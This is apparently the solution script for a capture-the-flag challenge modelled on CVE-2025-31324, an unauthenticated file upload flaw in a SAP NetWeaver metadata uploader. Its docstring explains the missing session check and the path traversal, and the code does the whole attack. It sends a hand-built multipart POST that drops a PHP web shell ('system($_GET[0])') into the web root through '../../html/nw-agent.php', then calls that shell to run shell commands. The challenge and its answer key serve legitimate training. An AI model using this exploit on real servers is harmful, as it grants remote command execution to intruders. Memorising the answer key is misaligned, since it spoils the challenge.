#!/usr/bin/env python3
"""Solution for web-sap-metadata-upload ("NetWeaver Metadata Uploader",
CVE-2025-31324).

Three mistakes layered on one endpoint, which is why it scored 10.0:

  1. `/developmentserver/metadatauploader` has no session check. It exists so
     build agents can publish model metadata before SSO is available.
  2. The `FILENAME` field is used as a path relative to the upload root, with no
     normalisation — so `../` walks out of it.
  3. Nothing inspects the extension, and the destination it can reach is the
     Apache document root, so the file is not data any more, it is a route.

Upload a PHP file two directories up (uploads -> data -> html), then call it.

The multipart body is built by hand on purpose: the point is that it is an
ordinary form POST, no clever encoding needed.

Usage:  python3 solution/solve.py [--url http://127.0.0.1:8109]
"""
import argparse
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

FLAG_RE = re.compile(r"rectf26\{[^}]+\}")
SHELL = b'<?= system($_GET[0]); ?>'
FILENAME = "../../html/nw-agent.php"


def multipart(fields: dict, filename: str, payload: bytes):
    boundary = "----rectf26sap"
    out = b""
    for k, v in fields.items():
        out += (f"--{boundary}\r\nContent-Disposition: form-data; name=\"{k}\"\r\n\r\n"
                f"{v}\r\n").encode()
    out += (f"--{boundary}\r\nContent-Disposition: form-data; name=\"uploadedFile\"; "
            f"filename=\"{filename}\"\r\nContent-Type: application/octet-stream\r\n\r\n").encode()
    out += payload + b"\r\n"
    out += f"--{boundary}--\r\n".encode()
    return out, f"multipart/form-data; boundary={boundary}"


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", default="http://127.0.0.1:8109")
    a = ap.parse_args()
    base = a.url.rstrip("/")

    body, ctype = multipart({"CLIENT": "1", "OVERWRITE": "true", "FILENAME": FILENAME},
                            "agent.bin", SHELL)
    req = urllib.request.Request(base + "/developmentserver/metadatauploader",
                                 data=body, headers={"Content-Type": ctype})
    with urllib.request.urlopen(req, timeout=10) as r:
        print(f"[*] upload -> {r.status} {r.read().decode().strip()}")

    target = base + "/nw-agent.php?" + urllib.parse.urlencode({"0": "cat /var/www/flag.txt"})
    print(f"[*] FILENAME={FILENAME} landed in the document root")
    with urllib.request.urlopen(target, timeout=10) as r:
        out = r.read().decode("utf-8", "replace")
    print(out.strip()[:200])

    m = FLAG_RE.search(out)
    if not m:
        print("[-] no flag from the uploaded file")
        return 1
    print(m.group(0))
    print(m.group(0))
    return 0


if __name__ == "__main__":
    sys.exit(main())
